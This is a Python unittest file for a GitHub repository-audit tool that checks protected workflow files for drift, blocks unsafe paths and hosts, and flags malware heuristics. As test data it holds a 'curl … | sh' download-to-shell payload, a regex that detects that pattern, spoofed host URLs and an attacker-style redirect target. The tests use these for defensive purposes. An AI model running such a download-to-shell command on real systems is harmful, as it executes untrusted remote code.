import base64
import sys
import unittest
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from engineer_defense import DefensePolicy, EngineerDefenseGuard
from repository_audit import (
    GitHubApiClient,
    _NoRedirectHandler,
    RepositoryAuditor,
    RepositoryTarget,
    compare_protected_files,
    is_protected_path,
    path_is_safe,
)


REPOSITORY = "example/allowed"
COMMIT_SHA = "a" * 40
TREE_SHA = "b" * 40


def _guard(root: Path | None = None) -> EngineerDefenseGuard:
    return EngineerDefenseGuard(
        DefensePolicy(
            allowed_roots=(root or Path.cwd(),),
            allowed_hosts=("api.github.com",),
            allowed_commands=(),
            max_steps=100,
        )
    )


class FakeApi:
    requests_used = 0

    def request(self, repository: str, resource: str, *, method: str = "GET", payload=None):
        self.requests_used += 1
        if resource.endswith("/commits/main"):
            return {"sha": COMMIT_SHA, "commit": {"tree": {"sha": TREE_SHA}}}
        if resource.endswith(f"/git/trees/{TREE_SHA}?recursive=1"):
            return {
                "truncated": False,
                "tree": [
                    {
                        "path": ".github/workflows/build.yml",
                        "mode": "100644",
                        "type": "blob",
                        "sha": "c" * 40,
                        "size": 18,
                    },
                    {
                        "path": "src/install.sh",
                        "mode": "100644",
                        "type": "blob",
                        "sha": "d" * 40,
                        "size": len(self.payload),
                    },
                ],
            }
        if resource.endswith(f"/git/blobs/{'d' * 40}"):
            return {
                "encoding": "base64",
                "content": base64.b64encode(self.payload).decode("ascii"),
            }
        if resource.endswith("/code-scanning/alerts?state=open&per_page=100"):
            return []
        if resource.endswith("/secret-scanning/alerts?state=open&per_page=100"):
            return []
        if resource.endswith("/issues?state=open&per_page=100"):
            return []
        if resource.endswith("/issues") and method == "POST":
            return {"number": 1}
        raise AssertionError(f"Unexpected API call: {method} {resource}")

    payload = b"curl https://example.invalid/payload " + b"| sh\n"


def _policy() -> dict:
    return {
        "repositories": [{"owner": "example", "name": "allowed", "default_branch": "main"}],
        "protected_globs": [".github/workflows/**"],
        "protected_exclusions": [],
        "source_extensions": [".sh"],
        "scan_limits": {
            "max_repositories": 1,
            "max_tree_entries": 100,
            "max_source_files_per_repo": 100,
            "max_file_bytes": 1024,
            "max_total_source_bytes_per_repo": 4096,
            "max_requests": 50,
            "max_response_bytes": 8192,
            "request_timeout_seconds": 1,
            "max_issues_created": 10,
            "max_open_issues_read": 100,
        },
        "malware_signatures": [
            {
                "id": "download-piped-to-shell",
                "severity": "high",
                "pattern": r"(?im)\b(?:curl|wget)\b[^\r\n|]{0,240}\|\s*(?:sh|bash)\b",
            }
        ],
        "github_alert_endpoints": [
            {"id": "code-scanning", "path": "code-scanning/alerts?state=open&per_page=100"},
            {"id": "secret-scanning", "path": "secret-scanning/alerts?state=open&per_page=100"},
        ],
    }


class RepositoryAuditTests(unittest.TestCase):
    def test_repo_paths_reject_traversal_and_hidden_controls(self):
        self.assertTrue(path_is_safe("src/module.py"))
        self.assertFalse(path_is_safe("../outside.py"))
        self.assertFalse(path_is_safe("src//module.py"))
        self.assertFalse(path_is_safe("src/\x00module.py"))
        self.assertFalse(path_is_safe(42))

    def test_protected_file_comparison_reports_addition_change_and_deletion(self):
        findings = compare_protected_files(
            {"change.yml": "a" * 40, "deleted.yml": "b" * 40},
            {"change.yml": "c" * 40, "added.yml": "d" * 40},
            REPOSITORY,
            COMMIT_SHA,
        )
        self.assertEqual(
            [item["title"] for item in findings],
            [
                "[Engineer] Protected file drift: added.yml",
                "[Engineer] Protected file drift: change.yml",
                "[Engineer] Protected file drift: deleted.yml",
            ],
        )

    def test_protection_globs_can_exclude_bot_workflow(self):
        self.assertTrue(
            is_protected_path(
                ".github/workflows/build.yml",
                [".github/workflows/**"],
                [".github/workflows/engineering-bot.yml"],
            )
        )
        self.assertFalse(
            is_protected_path(
                ".github/workflows/engineering-bot.yml",
                [".github/workflows/**"],
                [".github/workflows/engineering-bot.yml"],
            )
        )

    def test_scan_detects_drift_and_download_to_shell_without_execution(self):
        policy = _policy()
        api = FakeApi()
        baseline = {
            "repositories": {
                REPOSITORY: {
                    "protected_files": {
                        ".github/workflows/build.yml": "e" * 40,
                    }
                }
            }
        }
        result = RepositoryAuditor(policy, baseline, api, _guard()).scan(dry_run=True)

        self.assertEqual(result["status"], "complete")
        self.assertEqual(api.requests_used, 5)
        categories = {finding["category"] for finding in result["findings"]}
        self.assertEqual(categories, {"drift", "malware_heuristic"})
        self.assertTrue(all(event["action"] == "dry_run" for event in result["issue_events"]))

    def test_protected_symlink_is_compared_before_content_is_skipped(self):
        class SymlinkApi(FakeApi):
            def request(self, repository: str, resource: str, *, method: str = "GET", payload=None):
                if resource.endswith("/commits/main"):
                    return {"sha": COMMIT_SHA, "commit": {"tree": {"sha": TREE_SHA}}}
                if resource.endswith(f"/git/trees/{TREE_SHA}?recursive=1"):
                    return {
                        "truncated": False,
                        "tree": [
                            {
                                "path": ".github/workflows/link.yml",
                                "mode": "120000",
                                "type": "blob",
                                "sha": "e" * 40,
                                "size": 16,
                            }
                        ],
                    }
                if resource.endswith("/code-scanning/alerts?state=open&per_page=100"):
                    return []
                if resource.endswith("/secret-scanning/alerts?state=open&per_page=100"):
                    return []
                raise AssertionError(f"Unexpected API call: {method} {resource}")

        auditor = RepositoryAuditor(
            _policy(),
            {
                "repositories": {
                    REPOSITORY: {
                        "protected_files": {
                            ".github/workflows/link.yml": "e" * 40,
                        }
                    }
                }
            },
            SymlinkApi(),
            _guard(),
        )
        findings, _ = auditor._scan_repository(RepositoryTarget("example", "allowed", "main"))

        self.assertFalse(any(finding["category"] == "drift" for finding in findings))
        self.assertEqual(auditor.coverage_warnings[0]["category"], "symlink skipped")

    def test_api_client_rejects_unallowlisted_repositories_and_paths(self):
        repo = RepositoryTarget("example", "allowed", "main")
        client = GitHubApiClient(
            "placeholder-token",
            [repo],
            _guard(),
            max_requests=3,
            max_response_bytes=1024,
            timeout_seconds=1,
            opener=lambda *args, **kwargs: self.fail("Network request should not run"),
        )
        with self.assertRaises(PermissionError):
            client.request("example/other", "/repos/example/other/issues")
        with self.assertRaises(PermissionError):
            client.request(REPOSITORY, "/repos/example/allowed/../../other")
        with self.assertRaises(PermissionError):
            client.request(REPOSITORY, "/repos/example/allowed/git/trees/main", method="DELETE")

    def test_guard_requires_https_and_exact_host(self):
        guard = _guard()
        self.assertEqual(guard.validate_host("https://api.github.com/repos/example/allowed"), "api.github.com")
        for url in (
            "http://api.github.com",
            "https://api.github.com.evil.invalid",
            "https://api.github.com@evil.invalid",
            "https://api.github.com:444",
        ):
            with self.subTest(url=url), self.assertRaises(PermissionError):
                guard.validate_host(url)

    def test_github_api_redirects_are_not_followed(self):
        request = urllib.request.Request("https://api.github.com/repos/example/allowed")
        handler = _NoRedirectHandler()

        self.assertIsNone(
            handler.redirect_request(
                request,
                None,
                302,
                "Found",
                {},
                "https://attacker.invalid/collect",
            )
        )

    def test_issue_body_redacts_secrets_and_does_not_include_source(self):
        auditor = RepositoryAuditor(_policy(), {}, FakeApi(), _guard())
        body = auditor._issue_body(
            {
                "repository": REPOSITORY,
                "category": "malware_heuristic",
                "severity": "high",
                "title": "ignored title",
                "path": "src/file.py",
                "details": "Found suspicious token=abcdefghijklmnop on line 4.",
            }
        )
        self.assertIn("[REDACTED]", body)
        self.assertNotIn("abcdefghijklmnop", body)
        self.assertNotIn("ignored title", body)


if __name__ == "__main__":
    unittest.main()
